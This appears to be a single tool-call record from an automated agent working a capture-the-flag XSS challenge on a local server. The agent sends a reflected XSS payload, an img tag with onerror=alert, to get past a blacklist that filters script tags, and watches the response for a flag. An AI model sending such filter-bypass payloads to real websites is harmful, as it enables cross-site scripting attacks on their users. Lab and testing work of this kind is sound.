# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 200 with reflected onerror payload or filter message","directly_call_identifier":"verify_img_onerror_payload_reflection","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"keyword":"XSS","method":"GET","query-params":"name=\"\u003e\u003cimg src=x onerror=alert('XSS')\u003e","regexp-match":"(?i)(onerror|alert|TypeError|unconfigurable|flag\\{|CTF|can't use)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32828/page"},"next_movements":[{"content":"基础Script标签被过滤，确认服务端黑名单机制，转入事件处理器Payload验证","id":"browser_xss_alert_bypass","op":"done"}]}
```

